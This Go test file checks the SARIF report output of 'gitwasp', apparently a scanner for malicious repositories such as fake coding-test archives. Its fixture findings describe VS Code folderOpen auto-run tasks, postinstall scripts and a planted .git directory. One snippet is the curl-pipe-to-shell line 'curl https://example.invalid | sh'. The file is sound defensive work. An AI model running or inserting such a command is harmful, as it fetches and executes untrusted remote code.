package report_test

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"

	"github.com/Jehudavd/gitwasp/internal/model"
	"github.com/Jehudavd/gitwasp/internal/report"
)

func TestWriteSARIFEmptyAndPopulated(t *testing.T) {
	var emptyBuf bytes.Buffer
	safeRes := model.ScanResult{
		Target:  "./safe-repo",
		Mode:    "local (zero-execution)",
		Verdict: model.VerdictSafe,
	}
	if err := report.WriteSARIF(&emptyBuf, safeRes, "v0.3.0"); err != nil {
		t.Fatalf("WriteSARIF empty: %v", err)
	}

	var raw map[string]any
	if err := json.Unmarshal(emptyBuf.Bytes(), &raw); err != nil {
		t.Fatalf("invalid SARIF JSON: %v\n%s", err, emptyBuf.String())
	}
	if raw["version"] != "2.1.0" {
		t.Fatalf("expected SARIF version 2.1.0, got %v", raw["version"])
	}
	runs := raw["runs"].([]any)
	run0 := runs[0].(map[string]any)
	driver := run0["tool"].(map[string]any)["driver"].(map[string]any)
	if driver["name"] != "gitwasp" || driver["version"] != "v0.3.0" {
		t.Fatalf("unexpected driver metadata: %+v", driver)
	}
	if rules := driver["rules"].([]any); len(rules) != 0 {
		t.Fatalf("expected non-null empty rules array, got %+v", rules)
	}
	if results := run0["results"].([]any); len(results) != 0 {
		t.Fatalf("expected non-null empty results array, got %+v", results)
	}

	var buf bytes.Buffer
	popRes := model.ScanResult{
		Target:  "./coding-test.zip",
		Mode:    "zip archive (zero-extraction)",
		Verdict: model.VerdictDanger,
		Findings: []model.Finding{
			{
				RuleID:    "ARC-001",
				Title:     "Archive Embeds Pre-Built .git Directory",
				Severity:  model.SeverityCritical,
				File:      "./demo/.git/config",
				Line:      0,
				Detail:    "Embedded .git detected",
				Reference: "Contagious Interview",
			},
			{
				RuleID:   "IDE-001",
				Title:    "VS Code Auto-Execution Task (folderOpen)",
				Severity: model.SeverityHigh,
				File:     `.vscode\tasks.json`,
				Line:     4,
				Column:   2,
				Detail:   "Auto-runs on folderOpen",
				Snippet:  "curl https://example.invalid | sh",
			},
			{
				RuleID:   "IDE-001",
				Title:    "VS Code Auto-Execution Task (folderOpen)",
				Severity: model.SeverityCritical,
				File:     "sub/.vscode/tasks.json",
				Line:     7,
				Detail:   "Hidden terminal auto-run",
			},
			{
				RuleID:   "PKG-001",
				Title:    "Non-Allowlisted Install Lifecycle Script",
				Severity: model.SeverityMedium,
				File:     "package.json",
				Line:     12,
				Detail:   "postinstall runs script",
			},
			{
				RuleID:   "OBF-001",
				Title:    "Hidden Unicode / Trojan Source Characters",
				Severity: model.SeverityLow,
				File:     "tests/bom.test.js",
				Line:     1,
				Column:   3,
				Detail:   "UTF-8 BOM in test file",
			},
		},
	}

	if err := report.WriteSARIF(&buf, popRes, "v0.3.0"); err != nil {
		t.Fatalf("WriteSARIF populated: %v", err)
	}
	if err := json.Unmarshal(buf.Bytes(), &raw); err != nil {
		t.Fatalf("invalid populated SARIF JSON: %v\n%s", err, buf.String())
	}

	run0 = raw["runs"].([]any)[0].(map[string]any)
	driver = run0["tool"].(map[string]any)["driver"].(map[string]any)
	rules := driver["rules"].([]any)
	if len(rules) != 4 {
		t.Fatalf("expected 4 deduplicated rules, got %d (%+v)", len(rules), rules)
	}
	// IDE-001 had both HIGH and CRITICAL; deduplicated rule should reflect CRITICAL (9.5).
	for _, r := range rules {
		rm := r.(map[string]any)
		if rm["id"] == "IDE-001" {
			props := rm["properties"].(map[string]any)
			if props["security-severity"] != "9.5" {
				t.Fatalf("expected IDE-001 rule severity 9.5, got %v", props["security-severity"])
			}
		}
	}

	results := run0["results"].([]any)
	if len(results) != 5 {
		t.Fatalf("expected 5 results, got %d", len(results))
	}

	// Verify Line: 0 omits region and normalizes leading "./".
	res0 := results[0].(map[string]any)
	phys0 := res0["locations"].([]any)[0].(map[string]any)["physicalLocation"].(map[string]any)
	uri0 := phys0["artifactLocation"].(map[string]any)["uri"].(string)
	if uri0 != "demo/.git/config" {
		t.Fatalf("expected normalized uri demo/.git/config, got %q", uri0)
	}
	if _, hasRegion := phys0["region"]; hasRegion {
		t.Fatalf("expected region to be omitted when Line == 0, got %+v", phys0["region"])
	}

	// Verify Windows path normalization and startLine/startColumn on Line: 4, Col: 2.
	res1 := results[1].(map[string]any)
	phys1 := res1["locations"].([]any)[0].(map[string]any)["physicalLocation"].(map[string]any)
	uri1 := phys1["artifactLocation"].(map[string]any)["uri"].(string)
	if uri1 != ".vscode/tasks.json" {
		t.Fatalf("expected normalized uri .vscode/tasks.json, got %q", uri1)
	}
	reg1 := phys1["region"].(map[string]any)
	if reg1["startLine"] != float64(4) || reg1["startColumn"] != float64(2) {
		t.Fatalf("unexpected region on result 1: %+v", reg1)
	}

	// Verify MEDIUM -> warning, LOW -> note.
	if results[3].(map[string]any)["level"] != "warning" {
		t.Fatalf("expected warning for MEDIUM, got %v", results[3].(map[string]any)["level"])
	}
	if results[4].(map[string]any)["level"] != "note" {
		t.Fatalf("expected note for LOW, got %v", results[4].(map[string]any)["level"])
	}
	if !strings.Contains(buf.String(), "Ref: Contagious Interview") {
		t.Fatalf("expected reference text in SARIF message")
	}
}

func TestWriteSARIFNormalizesEdgeURIs(t *testing.T) {
	cases := []struct {
		input string
		want  string
	}{
		{input: "///sub/a.sh", want: "sub/a.sh"},
		{input: "", want: ".gitwasp"},
		{input: ".", want: ".gitwasp"},
	}

	for _, tc := range cases {
		var buf bytes.Buffer
		res := model.ScanResult{
			Verdict: model.VerdictWarn,
			Findings: []model.Finding{
				{
					RuleID:   "TEST-001",
					Title:    "URI test",
					Severity: model.SeverityLow,
					File:     tc.input,
					Detail:   "check uri normalization",
				},
			},
		}

		if err := report.WriteSARIF(&buf, res, "v0.3.0"); err != nil {
			t.Fatalf("WriteSARIF(%q): %v", tc.input, err)
		}

		var raw map[string]any
		if err := json.Unmarshal(buf.Bytes(), &raw); err != nil {
			t.Fatalf("unmarshal: %v", err)
		}

		run0 := raw["runs"].([]any)[0].(map[string]any)
		res0 := run0["results"].([]any)[0].(map[string]any)
		phys := res0["locations"].([]any)[0].(map[string]any)["physicalLocation"].(map[string]any)
		got := phys["artifactLocation"].(map[string]any)["uri"].(string)
		if got != tc.want {
			t.Errorf("WriteSARIF uri for %q = %q, want %q", tc.input, got, tc.want)
		}
	}
}
